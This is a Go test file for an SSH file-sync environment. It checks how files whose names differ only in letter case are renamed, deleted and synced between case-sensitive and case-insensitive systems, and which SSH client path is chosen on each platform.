func TestTwoSpellingsOfOneFile(t *testing.T) {
	start := func(t *testing.T) (*SSH, string) {
		t.Helper()
		root, _ := filepath.EvalSymlinks(t.TempDir())
		env, err := NewSSH(SSHOptions{Host: "box", SessionID: "s", Root: root, Guard: hostGuard{}, ListFiles: func(context.Context) ([]string, error) { return nil, nil }})
		if err != nil {
			t.Fatal(err)
		}
		for _, name := range []string{"Foo.tsx", "Comp/a.tsx", "Comp/AGENTS.md", "guarded/Bar.tsx"} {
			p := filepath.Join(root, name)
			os.MkdirAll(filepath.Dir(p), 0o755)
			if err := os.WriteFile(p, []byte("x"), 0o644); err != nil {
				t.Fatal(err)
			}
			env.baseline[name] = hashOf([]byte("x"))
		}
		if _, err := os.Lstat(filepath.Join(root, "foo.tsx")); err != nil {
			t.Skip("the file system here tells them apart")
		}
		return env, root
	}
	// Here and for both sides it is the same names.
	check := func(t *testing.T, env *SSH, root string, want ...string) {
		t.Helper()
		slices.Sort(want)
		if got := slices.Sorted(maps.Keys(onDisk(t, root))); !slices.Equal(got, want) {
			t.Errorf("here: %q, want %q", got, want)
		}
		if got := slices.Sorted(maps.Keys(env.baseline)); !slices.Equal(got, want) {
			t.Errorf("both sides have: %q, want %q", got, want)
		}
	}
	t.Run("renamed over there", func(t *testing.T) {
		env, root := start(t)
		there := map[string]bool{"foo.tsx": true, "comp/a.tsx": true, "comp/AGENTS.md": true, "guarded/bar.tsx": true}
		wanted := maps.Clone(there)
		delete(wanted, "comp/AGENTS.md") // held back
		env.respell(wanted, there)
		env.applyDeletes(there)
		// The guard keeps the last one's name, and it is no deleted file for that.
		check(t, env, root, "foo.tsx", "comp/a.tsx", "comp/AGENTS.md", "guarded/Bar.tsx")
		for listed, want := range map[string]string{"Foo.tsx": "foo.tsx", "Comp/a.tsx": "comp/a.tsx", "Comp/AGENTS.md": "comp/AGENTS.md", "comp/a.tsx": "comp/a.tsx", "guarded/Bar.tsx": "guarded/Bar.tsx", "New.tsx": "New.tsx"} {
			if got := env.nameThere(listed); got != want {
				t.Errorf("%s goes by %s, want %s", listed, got, want)
			}
		}
		// And back.
		delete(there, "foo.tsx")
		there["Foo.tsx"] = true
		env.respell(there, there)
		env.applyDeletes(there)
		check(t, env, root, "Foo.tsx", "comp/a.tsx", "comp/AGENTS.md", "guarded/Bar.tsx")
		if got := env.nameThere("Foo.tsx"); got != "Foo.tsx" {
			t.Errorf("Foo.tsx goes by %s", got)
		}
	})
	t.Run("two files over there", func(t *testing.T) {
		env, root := start(t)
		wanted := map[string]bool{"foo.tsx": true}
		notes, err := env.applyTar(tarOf(t, "foo.tsx", "another"), wanted)
		if err != nil || !strings.Contains(strings.Join(notes, " "), "the same file as Foo.tsx") {
			t.Errorf("said %q, %v", notes, err)
		}
		if again, left := wanted["foo.tsx"]; again || !left {
			t.Error("the second file was taken for settled, or for one that did not come")
		}
		if b, _ := os.ReadFile(filepath.Join(root, "Foo.tsx")); string(b) != "x" {
			t.Errorf("the first one became %q", b)
		}
		check(t, env, root, "Foo.tsx", "Comp/a.tsx", "Comp/AGENTS.md", "guarded/Bar.tsx")
	})
	t.Run("deleted here meanwhile", func(t *testing.T) {
		env, root := start(t)
		os.Remove(filepath.Join(root, "Foo.tsx"))
		there := map[string]bool{"foo.tsx": true, "Comp/a.tsx": true, "Comp/AGENTS.md": true, "guarded/Bar.tsx": true}
		wanted := map[string]bool{"foo.tsx": true}
		env.respell(wanted, there)
		if _, err := env.applyTar(tarOf(t, "foo.tsx", "x"), wanted); err != nil {
			t.Error(err)
		}
		env.applyDeletes(there)
		check(t, env, root, "foo.tsx", "Comp/a.tsx", "Comp/AGENTS.md", "guarded/Bar.tsx")
	})
}

// Two files here can be one for a machine that ignores case. The one it does not list is not
// deleted here for that.
func TestTwoFilesHereThatAreOneThere(t *testing.T) {
	root, _ := filepath.EvalSymlinks(t.TempDir())
	env, err := NewSSH(SSHOptions{Host: "box", SessionID: "s", Root: root, Guard: hostGuard{}, ListFiles: func(context.Context) ([]string, error) { return nil, nil }})
	if err != nil {
		t.Fatal(err)
	}
	for _, name := range []string{"Foo.tsx", "foo.tsx"} {
		os.WriteFile(filepath.Join(root, name), []byte(name), 0o644)
		env.baseline[name] = hashOf([]byte(name))
	}
	if len(onDisk(t, root)) != 2 {
		t.Skip("the file system here takes them for one as well")
	}
	there := map[string]bool{"foo.tsx": true}
	env.unseen["Foo.tsx"] = true
	env.applyDeletes(there)
	if got := onDisk(t, root); len(got) != 2 {
		t.Errorf("here: %q", got)
	}
	// Once it was listed it was there by itself, and what is gone now was deleted.
	delete(env.unseen, "Foo.tsx")
	env.applyDeletes(there)
	if got := onDisk(t, root); len(got) != 1 || got["foo.tsx"] == "" {
		t.Errorf("after a delete over there, here: %q", got)
	}
}

// The SSH client is the system's own, by its absolute path on each system.
func TestSSHProgramFor(t *testing.T) {
	if got := sshProgramFor("darwin", ""); got != "/usr/bin/ssh" {
		t.Errorf("darwin: %q", got)
	}
	if got := sshProgramFor("windows", `D:\Win`); got != `D:\Win\System32\OpenSSH\ssh.exe` {
		t.Errorf("windows: %q", got)
	}
	if got := sshProgramFor("windows", ""); got != `C:\Windows\System32\OpenSSH\ssh.exe` {
		t.Errorf("windows without SystemRoot: %q", got)
	}
}
